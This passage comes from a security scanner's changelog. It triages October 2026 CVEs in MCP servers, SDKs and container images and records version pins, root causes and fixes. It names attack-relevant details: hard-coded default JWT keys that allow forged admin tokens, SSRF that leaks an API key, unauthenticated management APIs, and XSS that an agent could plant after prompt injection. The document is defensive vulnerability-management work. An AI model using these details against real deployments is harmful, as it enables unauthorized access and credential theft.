present from 0.8.0, it runs only when the arguments include `--device-code`, and it
fetches both endpoints with no scheme check. `src/lib/device-authorization.ts` is
unchanged from 0.14.3 to 0.15.1, the newest release (2026-10-14), so 0.14.3 is only the
newest release at disclosure, and there is no fixed release. A pin on the version alone
would report every mcp-remote launch, so a pin row can now require a launch option
(`requires_arg`), and launch declarations keep their command line. An unpinned launch
with the flag is reported, since the newest release is affected; a dependency entry and
a lockfile record no arguments and are not. The CRITICAL pin for 0.1.16 to 0.1.38 is
unchanged. Sign in without `--device-code`, or check that the server's OAuth endpoints
are https.

**Wheels CLI (CVE-2026-111451), not yet filed, is out of scope.** NVD: "Inputs may
originate from CI variables, branch names, packages or an AI agent using the CLI's MCP
tools." Wheels CLI ships through Homebrew, Scoop, apt and yum, and Chocolatey, and
GHSA-cghp-86c6-6fjc lists its ecosystem as "other". None of these is a file AAK reads,
and npm's `wheels` is an unrelated static-site generator last published in 2022.
Upgrade to 4.1.2 or later.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-57496 | 9.6 | `netlicensing-mcp` (PyPI), `ghcr.io/labs64/netlicensing-mcp` and `labs64/netlicensing-mcp` (images) | **Floor raised** on `AAK-MCP-NETLICENSING-CVE-2026-54446-001`: 0.1.6 to 0.1.8, and the rule to CRITICAL. | #1001 |
| CVE-2026-109527 | 7.5 | `mcp` (PyPI) | **Floor raised** on `AAK-MCP-SDK-CVE-2026-52869-001`: 1.28.1 to 1.29.1, plus 2.0.0 up to 2.1.0. | #1002 |
| CVE-2026-109331 | 7.4 | `network-ai` (npm) | **New pin** `AAK-MCP-NETWORKAI-CVE-2026-109331-001`: from 5.14.0 up to 5.15.2. | #1003 |
| CVE-2026-109402 | 6.3 | `conductoross/conductor` (image) | **New pin** `AAK-MCP-CONDUCTOR-CVE-2026-109402-001`: from 3.22.0, and `latest`. No fixed release yet. | #1004 |
| CVE-2026-108716 | 5.3 | `mcp-remote` (npm, launched with `--device-code`) | **New pin** `AAK-MCP-REMOTE-CVE-2026-108716-001`: from 0.8.0. No fixed release yet. | #1005 |
| CVE-2026-111451 | 7.8 | Wheels CLI (Homebrew, Scoop, apt, yum, Chocolatey) | **Out of scope**, non-pinnable: no artifact AAK reads. Fixed in 4.1.2. | not filed |
| CVE-2026-59951 | 6.9 (4.0) | `mcp` (PyPI) | **New pin** `AAK-MCP-SDK-CVE-2026-59951-001`: from 1.8.0 up to 1.30.0, and from 2.0.0 up to 2.2.0. | not filed |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that, marked
(4.0).

Dispositioned at 2026-10-16T08:03:29Z.

## 2026-10-16 (v0.6.21): five disclosures, four new pins, the first on the MCP Java SDK

The watcher opened five `cve-response` issues at 17:01Z on 2026-10-15 (#995-#999),
all `sev/high`. Four of them are records the 2026-10-15 batch left for the watcher
(EdgeEver twice, NullHub and the MCP Java SDK), and the fifth, JetBrains Junie CLI,
was published that day. Each gets a pin, measured with the scanner on a firing
fixture and a negative one. Two are image pins, one an npm pin and one the first
pin on the MCP Java SDK, which needed the JVM reader to learn the SDK's group and
its BOM. NVD's CVSS 3.1 scores match the titles and `sev/` labels the watcher
filed, so nothing was corrected first. NVD text below is quoted from the API
record, read on 2026-10-15 and unchanged when re-read on 2026-10-16.

**EdgeEver (CVE-2026-109557, CVE-2026-109558) gets
`AAK-MCP-EDGEEVER-CVE-2026-109557-001` on its image, every tag below 1.113.0.**
NVD, CVE-2026-109557: "Attackers can set malicious names via MCP create_notebook,
rename_notebook or create_memo tools, running script on drag with access to the
desktop bridge's session token." NVD, CVE-2026-109558: "Attackers can write
templates containing HTML event handlers through an API or MCP token to run script
on preview and access the privileged window.edgeeverDesktop bridge." EdgeEver is a
knowledge base with a built-in MCP server, so this is not keyword noise: its MCP
tools are the write path, and an agent steered by prompt injection can plant either
payload. It is on neither npm nor PyPI. Its self-hosted server is the GHCR image
`ghcr.io/tianma-if/edgeever`, which ships the web UI with the API. Checked in the
source: at v1.33.0, the oldest image tag, and at v1.112.0, `setMemoDragPreview`
writes the label into `innerHTML`, `TemplatesPane` renders `marked.parse` output
through `dangerouslySetInnerHTML`, and `apps/api/src/mcp-tools.ts` defines the three
tools. The fix, `6b5027e8` (2026-10-12), lands right after v1.112.0 and is in
v1.113.0: the drag label goes through `textContent` and template HTML through
DOMPurify. The records' ranges start at 0.1.0 and 1.6.0, below the oldest image, so
every image tag below 1.113.0 carries both. GHCR tags each release as both `X.Y.Z`
and `vX.Y.Z`. The one-command installer, the default install, pulls `latest` and
updates it daily, and `latest` was the 1.120.0 digest on 2026-10-15. The project's
own compose file reads the tag from `${EDGE_EVER_VERSION:-latest}`, which its
Docker guide sets with `export` in the shell, so no file states it; a limitations
fixture proves that gap. Upgrade to 1.113.0 or later.

**NullHub (CVE-2026-110616) gets `AAK-MCP-NULLHUB-CVE-2026-110616-001` on its
image, every tag through v2026.5.29 and `latest`.** NVD: "NullHub through 2026.5.29
contains a missing authentication vulnerability that allows unauthenticated
attackers to access the /api/* management API because the auth_token field defaults
to null and is never assigned." NullHub manages nullclaw agent instances, their
provider credentials, cron jobs and MCP servers. It is a Zig program shipped as
release binaries and the GHCR image `ghcr.io/nullclaw/nullhub`, whose default
command serves on `0.0.0.0`; npm and PyPI have no `nullhub`. Checked in the source:
`server.zig` checks a bearer token only when `auth_token` is set, and no code
assigns it at v2026.3.2, the oldest image tag, at v2026.5.29, the newest release, or
on `main`, whose eleven later commits harden instance routes and add docs. So there
is no fixed release. `latest` was the v2026.5.29 digest on 2026-10-15, so an
untagged reference is reported too, and the floor sits just past v2026.5.29, as
MetaMCP's does. NVD also gives a CVSS 4.0 score of 9.2. Until a fix ships, run
NullHub on loopback behind an authenticating proxy.

**JetBrains Junie CLI (CVE-2026-111091) gets `AAK-MCP-JUNIE-CVE-2026-111091-001`,
`@jetbrains/junie` and `@jetbrains/junie-cli` from 888.0.0 below 2548.5.0.** NVD: "In
JetBrains Junie CLI before 26.8.3 code execution was possible via an untrusted
project's MCP server configuration". JetBrains' bulletin renders client-side and
adds nothing a script can read, so the record, which JetBrains wrote as the CNA, is
the vendor's statement. The npm package is a launcher: its `junieVersion` field names
the build it downloads from the JetBrains/junie releases, and its version is that
build number. The GitHub release "Junie Release 26.8.3 (2548.5)" and npm 2548.5.0
are both dated 2026-08-03, and 2470.4.0 (26.7.27) is the npm release before them.
Checked in the release jars: 888.112, the oldest `@jetbrains/junie`, and 2470.4
resolve the project's `.junie/mcp/mcp.json` (`McpConfigPaths`, `JunieProjectPaths`),
and 2548.5 adds `ProjectMcpServersPreview`, a trust prompt that lists the project's
MCP servers; 2470.4 has no trust classes. `@jetbrains/junie-cli`, the earlier name,
installed EAP builds below 888 from August 2025 to February 2026, which were not
checked, and published an empty 1.0.0, so the pin starts at 888.0.0. Junie is
usually installed by a script, Homebrew or `npm install -g`, which no file AAK
reads. Like the Claude Code pins, this one reads a project's package.json or
lockfile, and since `latest` (3110.7.0) is fixed, a stated version is required.
Upgrade to 2548.5.0 (26.8.3) or later.

**The MCP Java SDK (CVE-2026-108395) gets `AAK-MCP-JAVASDK-CVE-2026-108395-001`,
`mcp` and `mcp-core` from 0.8.0 below 0.18.4, from 1.0.0 below 1.1.4, and 2.0.0.**
NVD: "the Servlet-based SSE, Streamable HTTP, and Stateless server transports read an
HTTP request body into memory without enforcing a maximum size." The record names
`io.modelcontextprotocol.sdk:mcp` from 0.8.0 and `mcp-core` from 0.13.0;
GHSA-4x8c-5vv7-973f lists only `mcp-core`, from 0.18.0, from 1.0.0 and at 2.0.0.
Checked in the source: `HttpServletSseServerTransportProvider` arrives in 0.8.0, and
the Servlet transports read the body with an unbounded `readLine()` loop through
0.12.1 in `mcp`, then in `mcp-core` at 0.13.0, 0.18.3, 1.0.0-RC3, 1.0.2, 1.1.3,
2.0.0-M1, 2.0.0-RC1 and 2.0.0. 0.18.4, 1.1.4 and 2.0.1 read through a bounded
`readBody`, and 2.1.0, released on 2026-10-15, keeps it. 1.0.x has no fixed release.
From 0.13.0 the `mcp` bundle's POM depends on `mcp-core` at its own version, so both
names are pinned. 0.7.0's older `HttpServletSseServerTransport` reads the same way,
but the record starts at 0.8.0, so it is not claimed. At every affected tag the
SDK's quickstart declares `mcp` with no version and imports `mcp-bom` (1.1.0 at
v1.1.3), so `jvm_mcp_sdk_pins` learned three things: a pin's own Maven group (the
Java SDK's is `io.modelcontextprotocol.sdk`, the Kotlin SDK's
`io.modelcontextprotocol`), a range per release line, and the BOM's version for a
versionless artifact in the same file. The Kotlin pins read as before, and a JVM
finding now sits on the dependency's line. The SDK that Spring AI's starters pull in
is not read. Upgrade to 0.18.4, 1.1.4 or 2.0.1 or later on your release line.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-109557 | 8.7 | `ghcr.io/tianma-if/edgeever` (image) | **New pin** `AAK-MCP-EDGEEVER-CVE-2026-109557-001`: below 1.113.0, every tag from 1.33.0. | #995 |
| CVE-2026-109558 | 8.7 | `ghcr.io/tianma-if/edgeever` (image) | Same pin; the template preview, fixed by the same commit. | #996 |
| CVE-2026-110616 | 8.1 | `ghcr.io/nullclaw/nullhub` (image) | **New pin** `AAK-MCP-NULLHUB-CVE-2026-110616-001`: through v2026.5.29 and `latest`. No fixed release yet. | #997 |
| CVE-2026-111091 | 7.8 | `@jetbrains/junie`, `@jetbrains/junie-cli` (npm) | **New pin** `AAK-MCP-JUNIE-CVE-2026-111091-001`: from 888.0.0 up to 2548.5.0, which is Junie 26.8.3. | #998 |
| CVE-2026-108395 | 7.5 | `io.modelcontextprotocol.sdk:mcp`, `mcp-core` (Maven) | **New pin** `AAK-MCP-JAVASDK-CVE-2026-108395-001`: from 0.8.0 up to 0.18.4, from 1.0.0 up to 1.1.4, and 2.0.0. | #999 |

CVSS is NVD's CVSS 3.1 score.

Dispositioned at 2026-10-16T04:13:54Z.

## 2026-10-15 (v0.6.21): five disclosures and eleven held-back records, two new pins, four rules extended, four out of scope

The watcher opened five `cve-response` issues at 11:29Z on 2026-10-15 (#982-#986),
two `sev/critical` and three `sev/high`. A dry run of the watcher found 26 more
MCP records in its 7-day window, held back by its five-per-run cap, and eleven of
them are triaged here as well, so it does not file them: six are fixed in the same
releases as #982 to #986 and ride on the same pins, one is fixed below an existing
pin's floor, and four are out of scope. The other fifteen need new pins or floor
changes and are left for the watcher; they are listed in the PR rather than here,
because the watcher treats any CVE id in this file as tracked. Two pins are new,
obsidian-tc on npm and its GHCR image and Nginx UI on its Docker Hub image, each
measured with the scanner on a firing fixture and a negative one. NVD scores the
five filed records, and the titles and `sev/` labels the watcher filed already
match, so nothing was corrected first. NVD text below is quoted from the API
record, read on 2026-10-15.

**obsidian-tc (CVE-2026-77366, CVE-2026-77363, CVE-2026-77364, CVE-2026-77361,
CVE-2026-77362) gets `AAK-MCP-OBSIDIANTC-CVE-2026-77366-001`, every release below
1.3.1.** NVD, CVE-2026-77366: "Prior to 1.3.1, tool dispatch does not compare the
caller-controlled input.vault value with the vault bound to the caller, the JSON
Web Token (JWT) has no vault claim, and the folder access-control list is shared
globally." NVD, CVE-2026-77363: "Prior to 1.3.1, the Streamable HTTP transport does
not validate the Host or Origin header or enable DNS-rebinding protection." The
server is the npm package `obsidian-tc`, which its MCP Registry entry names, and the
image `ghcr.io/the-40-thieves/obsidian-tc`, which its install docs run, so the rule
has a row in each reader. Checked in the npm tarballs: 1.0.1, the first release
with a server, 1.0.2 and 1.2.1 resolve each vault tool's `vault` argument against
every configured vault and check neither Host nor Origin, and `auth.mode: "none"`
answers as the all-scopes `http-local` caller. 1.3.1 (2026-07-03) carries both
fixes, `38b4992` and `6428bfe`, and there is no 1.3.0. The three held-back records,
a fail-open default ACL that exposes `.obsidian` plugin secrets (CVE-2026-77364), a
symlink read-ACL bypass (CVE-2026-77361) and bridge tools that return denied notes'
data (CVE-2026-77362), all give `< 1.3.1` in their advisories, and the bridge tools
and the `readPaths` ACL are in 1.0.1's bundle, so they join the rule at its CRITICAL
severity. 0.0.1 and the scoped `@the-40-thieves/obsidian-tc` are placeholders with
no server and are not reported. `latest` is 1.33.1 on npm and GHCR, and the README
launches an unpinned `npx -y obsidian-tc`, so the npm row needs a stated version.
NVD scores CVE-2026-77363 8.8; its GitHub advisory says 9.6 with a changed scope.
Upgrade to 1.3.1 or later.

**CVE-2026-77363 is also listed on `AAK-DNS-REBIND-001`.** That rule flags a file
that builds the SDK's StreamableHTTP transport with no Host allow-list anywhere in
the project. Probed on obsidian-tc's own `transports/http.ts`, `cli.ts` and
`config.schema.ts`, it fires at v1.0.1 and v1.2.1 and clears at v1.3.1, which
threads `allowedHosts` through the CLI and the config schema. obsidian-tc is
AGPL-3.0-only, so the fixture pair (`cve-2026-77363-obsidian-tc-rebind`) is written
by hand and keeps only the constructs that decide the rule.

**Nginx UI (CVE-2026-84317, CVE-2026-84318, CVE-2026-84319, CVE-2026-84360) gets
`AAK-MCP-NGINXUI-CVE-2026-84317-001` on its image, from 2.0.1 up to 2.4.1.** NVD,
CVE-2026-84318: "From 2.0.0-rc.6 until 2.4.1, the MCP tool nginx_config_add writes
nginx configuration files to disk and triggers an nginx reload without calling
config.ValidateConfigFile." CVE-2026-84317 reports the same defect, and the
held-back CVE-2026-84319 reports it a third time, for a secondary user. Nginx UI is
a Go binary with no npm or PyPI artifact, and its README deploys the Docker Hub
image `uozi/nginx-ui`. Checked in the source: `mcp/config/` is absent at
2.0.0-rc.5 and present at rc.6, and through 2.4.0 `handleNginxConfigAdd` writes and
reloads without `ValidateConfigFile`. The validator itself first ships in 2.3.9
(`3e411d38`), so before that no path blocked these directives and the MCP tool
wrote them as the REST API did; the records' range covers both. The fix, `23d1934`,
is in 2.4.1 and not 2.4.0, although GHSA-76pm-mq2q-9gcr stops its range at 2.3.11.
The held-back CVE-2026-84360 has the same range. NVD: "the HTTP configuration
mutation routes require RequireSecureSession, but /mcp and /mcp_message require only
ordinary authentication". `RequireSecureSession` guards the REST configuration
routes from rc.6, and 2.4.1 adds it for the sensitive MCP tools. Docker Hub tags
2.0.0 and its betas and release candidates so that all of them read as 2.0.0, and
most of them predate the MCP tools, so the pin starts at 2.0.1 and rc.6 to 2.0.0 go
unreported; a limitations fixture proves it. `latest` was the v2.8.4 digest on
2026-10-15. Upgrade to 2.4.1 or later.

**IBM ContextForge (CVE-2026-53709) joins `AAK-MCP-CONTEXTFORGE-CVE-2026-77822-001`.**
NVD: "A remote unauthenticated attacker can therefore mint accepted administrator
tokens without a database account." GHSA-m8rv-5m6m-32ff gives
`mcp-contextforge-gateway` `<= 1.0.1`, patched 1.0.2, and the fix, `2af690f`, is in
v1.0.2 and not v1.0.1. Checked in the wheels: 1.0.1 defaults `JWT_SECRET_KEY` to
`my-test-key-but-now-longer-than-32-bytes` with `require_user_in_db=False`, and
0.1.0 already shipped `my-test-key`. 1.0.2 lists both keys as weak, rejects them in
staging and production but only warns in development, and turns
`require_user_in_db` on. The CRITICAL pin's 1.0.9 floor has no lower bound, so every
affected release already fires. The held-back CVE-2026-53711, a stored XSS in the
Admin UI's Global Prompts that NVD dates "From 0.2.0 until 0.3.1", joins it too:
`viewPrompt` writes the saved template into `innerHTML` in the 0.1.0 to 0.3.0 wheels
and sets `textContent` from 0.3.1, so the real range starts at 0.1.0. The rule now
carries MCP07 and ASI03 for its two authentication CVEs, and its remediation says to
replace `JWT_SECRET_KEY`, since a forged token keeps working while the old key is
configured.

**Flyto2 Core (CVE-2026-55786) joins `AAK-MCP-FLYTO-CVE-2026-67425-001`.** NVD:
"From 2.26.2 until 2.26.4, the HTTP MCP POST /mcp route accepts unauthenticated
JSON-RPC tools/call requests and forwards execute_module arguments to the module
registry without the require_auth dependency used by the REST execution routes."
GHSA-h9f9-h6gm-wc85 gives `flyto-core` `>= 2.26.2, < 2.26.4`. Checked in the wheels:
the POST handler in `core/api/routes/mcp.py` has no `require_auth` in 2.26.3, and
2.26.4 (`db7f116`) adds it. The HIGH pin's 2.26.6 floor has no lower bound, so
2.26.2 and 2.26.3 already fire. The rule now carries MCP05, MCP07 and ASI05 for it.

**mac-shell-mcp (CVE-2026-108953) is out of scope.** NVD: "mac-shell-mcp before
2.0.0 contains an OS command injection vulnerability that allows MCP clients to
bypass the command whitelist by injecting shell metacharacters into execute_command
arguments." Before 2.0.0, cfdude/mac-shell-mcp was installed from a git clone and
started by path, which states no version. Its only npm release,
`@the_cfdude/mac-shell-mcp` 2.0.0 (2026-09-24), carries the fix (`932ce73`), so no
artifact AAK reads holds an affected version. npm's unscoped `mac-shell-mcp` 1.0.4
is a 2025 republish of the early code by another account, which the record does not
name, so it is not claimed. Upgrade to 2.0.0 or later.

**Wanwu (CVE-2026-108855, CVE-2026-108856) is out of scope, as #977 was.** NVD,
CVE-2026-108855: "UnicomAI Wanwu through 0.6.5 contains a missing authorization
vulnerability that allows any authenticated enabled user to revoke other users'
AppKeys for arbitrary apps via the unpublish endpoint." NVD, CVE-2026-108856: "...
allows authenticated users to mint AppKeys bound to other users' MCP servers via
POST /v1/appspace/app/key." The compose file still takes every image reference from
`${WANWU_*_IMAGE}` in `.env.image.*`, which the image reader does not open. v0.6.5
(2026-09-18) is the newest release, so neither has a fixed release yet.

**phpMyFAQ (CVE-2026-108851) is out of scope, like InnoShop (#958).** NVD: "phpMyFAQ
through 4.1.10 contains a missing authorization vulnerability in the MCP server
faq_search tool that allows MCP clients to read restricted FAQs because
Search::searchDatabase() never applies user or group permission checks." phpMyFAQ
ships as release zips and the Packagist package `thorsten/phpmyfaq`, and AAK reads
no `composer.json` or `composer.lock`. The Docker Hub image `phpmyfaq/phpmyfaq`
stops at 2.9 and 3.0-alpha tags, long before the MCP server arrived in 4.1.0. 4.1.10
is the newest release, so there is no fixed release yet.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-77366 | 9.9 | `obsidian-tc` (npm) and `ghcr.io/the-40-thieves/obsidian-tc` (image) | **New pin** `AAK-MCP-OBSIDIANTC-CVE-2026-77366-001`: below 1.3.1 (1.0.1 to 1.2.1). | #982 |
| CVE-2026-53709 | 9.8 | `mcp-contextforge-gateway` (PyPI) | No new rule, no new pin. Fixed in 1.0.2, below the 1.0.9 floor; recorded against `AAK-MCP-CONTEXTFORGE-CVE-2026-77822-001`. | #983 |
| CVE-2026-77363 | 8.8 | `obsidian-tc` (npm, image) | Same pin as CVE-2026-77366, and recorded against `AAK-DNS-REBIND-001`, which fires on the affected transport shape. | #984 |
| CVE-2026-84317 | 8.8 | `uozi/nginx-ui` (image) | **New pin** `AAK-MCP-NGINXUI-CVE-2026-84317-001`: from 2.0.1 up to 2.4.1. | #985 |
| CVE-2026-84318 | 8.8 | `uozi/nginx-ui` (image) | Same pin; the same defect as CVE-2026-84317. | #986 |
| CVE-2026-55786 | 8.4 | `flyto-core` (PyPI) | No new rule, no new pin. 2.26.2 up to 2.26.4, below the 2.26.6 floor; recorded against `AAK-MCP-FLYTO-CVE-2026-67425-001`. | not filed |
| CVE-2026-84319 | 8.3 | `uozi/nginx-ui` (image) | Same pin as CVE-2026-84317, a third report of its defect. | not filed |
| CVE-2026-84360 | 8.1 | `uozi/nginx-ui` (image) | Same pin; the MCP routes skip the secure-session step-up from 2.0.0-rc.6 to 2.4.0. | not filed |
| CVE-2026-108953 | 7.8 | mac-shell-mcp (git clone; npm `@the_cfdude/mac-shell-mcp` from 2.0.0) | **Out of scope**, non-pinnable: no affected version was published to a registry. Fixed in 2.0.0. | not filed |
| CVE-2026-77364 | 6.5 | `obsidian-tc` (npm, image) | Same pin as CVE-2026-77366. | not filed |
| CVE-2026-108855 | 5.4 | Wanwu (compose stack, image set in `.env`) | **Out of scope**, non-pinnable, the #977 basis. No fixed release yet. | not filed |
| CVE-2026-53711 | 5.1 | `mcp-contextforge-gateway` (PyPI) | No new rule, no new pin. 0.1.0 up to 0.3.1 (the record says from 0.2.0), below the 1.0.9 floor; recorded against the ContextForge pin. | not filed |
| CVE-2026-77361 | 4.7 | `obsidian-tc` (npm, image) | Same pin as CVE-2026-77366. | not filed |
| CVE-2026-77362 | 4.3 | `obsidian-tc` (npm, image) | Same pin as CVE-2026-77366. | not filed |
| CVE-2026-108856 | 4.2 | Wanwu (compose stack, image set in `.env`) | **Out of scope**, non-pinnable, the #977 basis. No fixed release yet. | not filed |
| CVE-2026-108851 | 3.3 | phpMyFAQ (Packagist `thorsten/phpmyfaq`) | **Out of scope**, non-pinnable: Composer. No fixed release yet (4.1.10 is newest). | not filed |

CVSS is NVD's CVSS 3.1 score, except CVE-2026-53711, for which NVD gives only a CVSS
4.0 score.

Dispositioned at 2026-10-15T13:17:23Z.

## 2026-10-13 (v0.6.21): six disclosures, two new image pins, one JVM pin, one npm pin, two out of scope

The watcher opened one `cve-response` issue at 12:50Z on 2026-10-11 (#963) and
five at 21:58Z (#973-#977), three of them `sev/high`. Four get a pin: two on
container images, one on Maven coordinates through the JVM reader and one on npm,
each measured with the scanner on a firing fixture and a negative one. Two are out of scope: a Go library, and a compose stack that keeps its image
reference in an `.env` file. NVD scores all six, and the titles and `sev/` labels
the watcher filed already match, so nothing was corrected first. NVD text below is
quoted from the API record, read on 2026-10-13.

**Unla (CVE-2026-108865) gets `AAK-MCP-UNLA-CVE-2026-108865-001` on its gateway
images, every tag through v0.10.0.** NVD: "AmoyLab Unla through 0.10.0 contains an
authentication bypass vulnerability that allows unauthenticated attackers to obtain
valid access tokens because the OAuth2 server never authenticates a resource
owner." Unla, formerly mcp-gateway, is a Go MCP gateway with no PyPI or npm
artifact. It ships as `ghcr.io/amoylab/unla/allinone` and
`ghcr.io/amoylab/unla/mcp-gateway`, and its Chinese README names the Aliyun mirror
`registry.ap-southeast-1.aliyuncs.com/amoylab/unla-allinone`, which carries the same
tags. Checked in the source: OAuth2 support (`7d15eec`, 2025-06-06) is first in
v0.6.0, the `amoylab/unla` images start at v0.7.0, and at v0.10.0 `Authorize` issues
a code once the client and redirect URI check out, with no step that identifies a
user. `internal/auth/oauth.go` has not changed since 2025-10-11, and v0.10.0
(2026-08-04) is the newest release, so there is no fixed release. On 2026-10-13
`latest` was the v0.10.0 digest for both GHCR images, so `latest` is reported; the
`main` tag states no version and is not. The OAuth2 server is in the gateway, so
`ghcr.io/amoylab/unla/web` is not pinned. Unla's all-in-one compose file writes
`${IMAGE:-ghcr.io/amoylab/unla/allinone:latest}`, which the image reader does not
resolve, so such an instance is reported only where a file states the image.

**MCP Kotlin SDK (CVE-2026-108714) gets `AAK-MCP-KOTLINSDK-CVE-2026-108714-001`
from 0.7.3, the JVM reader's second entry.** NVD: "MCP Kotlin SDK through 0.15.0
contains an uncontrolled memory allocation vulnerability that allows remote clients
to exhaust server memory because Application.mcpWebSocket installs Ktor WebSockets
without a maxFrameSize limit." `jvm_mcp_sdk_pins` already reads the SDK's Gradle,
version-catalog and Maven coordinates for CVE-2026-53937, so this one is pinnable,
and the module now takes a table of pins. Checked in the source and on Maven
Central: `Application.mcpWebSocket` is absent at 0.7.2, arrives in 0.7.3 with
`install(WebSockets)` and no `maxFrameSize`, and is unchanged through 0.15.0
(2026-07-28), the newest release. Nothing on `main` has touched the file since
April, so there is no fixed release. The extension is in `kotlin-sdk-server`, which
the `kotlin-sdk` umbrella pulls in (its 0.15.0 POM depends on it), so the pin reads
`kotlin-sdk-server`, `kotlin-sdk` and their `-jvm` variants, and not
`kotlin-sdk-core` or `kotlin-sdk-client`. Until a fix ships, install `WebSockets`
with a `maxFrameSize` and register the endpoint with `Route.mcpWebSocket`, which does
not install the plugin. The CVE-2026-53937 fixtures on 0.13.0 and 0.15.0 now report
this rule too, so their tests assert only their own rule.

**mcp-go (CVE-2026-108859) is out of scope.** NVD: "mcp-go through 1.2.1 contains a
denial of service vulnerability in StreamableHTTPServer.ServeHTTP that allows remote
unauthenticated attackers to exhaust memory by sending oversized POST bodies."
mcp-go is the Go module `github.com/mark3labs/mcp-go`, a library compiled into each
server, with no image of its own. No AAK reader opens `go.mod`, the basis the SiYuan
rows (#632) and the `mcp-shell` row took. v1.2.1 (2026-10-09) is the newest release,
and `server/streamable_http.go` on `main` still reads the body with
`io.ReadAll(r.Body)`, so there is no fixed release yet. Until there is, wrap the
handler in `http.MaxBytesHandler` or cap the body size at a reverse proxy.
`tests/test_cve_triage_2026_10_13.py` holds the boundary: a `go.mod` that requires
mcp-go 1.2.1 produces no finding for this CVE.

**@elvix.is/sdk (CVE-2026-108542) gets `AAK-MCP-ELVIX-CVE-2026-108542-001`, 0.1.0 up
to 0.10.2.** NVD: "Affected by this vulnerability is an unknown functionality of the
file src/mcp/index.ts of the component MCP Request Handler. The manipulation of the
argument path results in server-side request forgery." The npm package is
`@elvix.is/sdk`, from 021is/elvix-sdk, the repository the public report names; npm
has no `elvix`, `elvix-sdk` or `@021is/elvix-sdk`. Checked in the tarballs: 0.1.0,
the MCP server's first release, and 0.10.1 build each request as
`new URL(args.path ?? tool._meta.path, baseUrl)` and send it with the Bearer
`ELVIX_API_KEY`, so an absolute URL in `path` takes the key to any host. 0.10.2
(`ed0c622`, 2026-08-30) binds every tool to its manifest path, refuses another
origin and does not follow redirects. NVD repeats VulDB's note that the vendor did
not respond, but 0.10.2 shipped three days after the public report, and npm marks
0.0.0 to 0.10.1 deprecated: "Security: MCP tool arguments could redirect the request
and leak ELVIX_API_KEY. Upgrade to >=0.10.2 and rotate any key used with the MCP
server." 0.0.0 is an empty placeholder, so the pin starts at 0.1.0. Upgrade to
0.10.2 or later and rotate the key.

**Trinity (CVE-2026-108756) gets `AAK-MCP-TRINITY-CVE-2026-108756-001` on its backend
image, through 0.9.5.** NVD: "Abilityai Trinity through 0.9.5 contains a missing
authorization vulnerability in the Telegram router that allows agent-scoped MCP API
keys to perform human-only binding operations." The Trinity server is on neither
PyPI nor npm: PyPI's `trinity-cli` is its command-line client on its own 0.2.x line,
and PyPI's `trinity` is an Ethereum client. Its backend ships as
`ghcr.io/abilityai/trinity-backend`, tagged by release from 0.9.5-rc1. Checked in
the source: an agent-scoped key resolves to the agent's owner, and
`configure_telegram_bot` and `delete_telegram_binding` check ownership only, with no
`reject_agent_principal`, at v0.9.5 and at v1.0.0-rc2 (2026-10-10). So there is no
fixed release, and on 2026-10-13 `latest` was the 0.9.5 digest. The pin follows
NVD's range: the 1.0.0 release candidates read as 1.0.0 and are not reported,
although they still lack the check, so the floor needs another look when 1.0.0
ships. Trinity's own compose files build the backend from source or write
`trinity-backend:${TRINITY_IMAGE_TAG:-latest}`, so the pin reports a deployment that
states the tag in a manifest, as with Kortix.

**Wanwu (CVE-2026-108854) is out of scope.** NVD: "Wanwu before 0.6.3 contains an
insecure direct object reference vulnerability that allows any authenticated
enabled user to delete other users' legacy AppKeys by supplying a numeric apiId."
Wanwu (UnicomAI/wanwu) is on neither PyPI nor npm, and its compose file takes each
service's whole image reference from `${WANWU_BACKEND_IMAGE}`, set in
`.env.image.amd64` and `.env.image.arm64`. The image reader opens neither file, so
the official deployment never states its version in a file AAK reads. The image
itself, `crpi-6pj79y7ddzdpexs8.cn-hangzhou.personal.cr.aliyuncs.com/wanwulite/wanwu-backend`,
is on an account-scoped Aliyun registry whose tags could not be listed from here.
Checked in the source: `DelAppKey` deletes by id alone from v0.3.3 through v0.6.2,
and v0.6.3 (tag 2026-08-17, fix `13d0b22`) scopes it to the caller's user and
organization. v0.6.5 is the newest release. Upgrade to v0.6.3 or later.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-108865 | 8.2 | `ghcr.io/amoylab/unla/allinone`, `ghcr.io/amoylab/unla/mcp-gateway` and the Aliyun mirror (images) | **New pin** `AAK-MCP-UNLA-CVE-2026-108865-001`: every tag through v0.10.0, and `latest`. No fixed release. | #973 |
| CVE-2026-108714 | 7.5 | `io.modelcontextprotocol:kotlin-sdk-server` and `kotlin-sdk` (Maven) | **New pin** `AAK-MCP-KOTLINSDK-CVE-2026-108714-001`: 0.7.3 and later. No fixed release. | #974 |
| CVE-2026-108859 | 7.5 | `github.com/mark3labs/mcp-go` (Go module) | **Out of scope**, non-pinnable, and no fixed release yet. | #975 |
| CVE-2026-108542 | 6.3 | `@elvix.is/sdk` (npm) | **New pin** `AAK-MCP-ELVIX-CVE-2026-108542-001`: 0.1.0 up to 0.10.2. | #963 |
| CVE-2026-108756 | 5.4 | `ghcr.io/abilityai/trinity-backend` (image) | **New pin** `AAK-MCP-TRINITY-CVE-2026-108756-001`: up to and including 0.9.5, and `latest`. No fixed release. | #976 |
| CVE-2026-108854 | 5.4 | Wanwu (compose stack, image set in `.env`) | **Out of scope**, non-pinnable. Fixed in v0.6.3. | #977 |

CVSS is NVD's CVSS 3.1 score.

## 2026-10-11 (v0.6.21): seven disclosures, two new npm pins, one new image pin, four out of scope

The watcher opened five `cve-response` issues at 21:44Z on 2026-10-10 (#953-#957)
and two at 05:46Z on 2026-10-11 (#958, #959). Two get an npm pin and one a
container image pin, each measured with the scanner on a firing fixture and a
negative one. Four are out of scope: two desktop apps, a Composer project and a
Maven application, none with an artifact the pin scanners read. NVD scores all
seven, and the titles and `sev/medium` labels the watcher filed already match, so
nothing was corrected first. NVD text below is quoted from the API record, read on
2026-10-11.

**argocd-mcp (CVE-2026-108585) gets `AAK-MCP-ARGOCD-CVE-2026-108585-001`, every
version.** NVD: "argocd-mcp (Argo CD MCP Server) through 0.9.0 contains a path
traversal vulnerability in the delete_application tool that allows MCP clients to
reach unintended API endpoints via unvalidated applicationName values." The npm
package `argocd-mcp` is argoproj-labs/mcp-for-argocd, the repository NVD cites.
Checked in the tarballs: 0.0.1, the first release, and 0.9.0, the newest
(2026-08-11), both build `/api/v1/applications/${applicationName}` from the raw
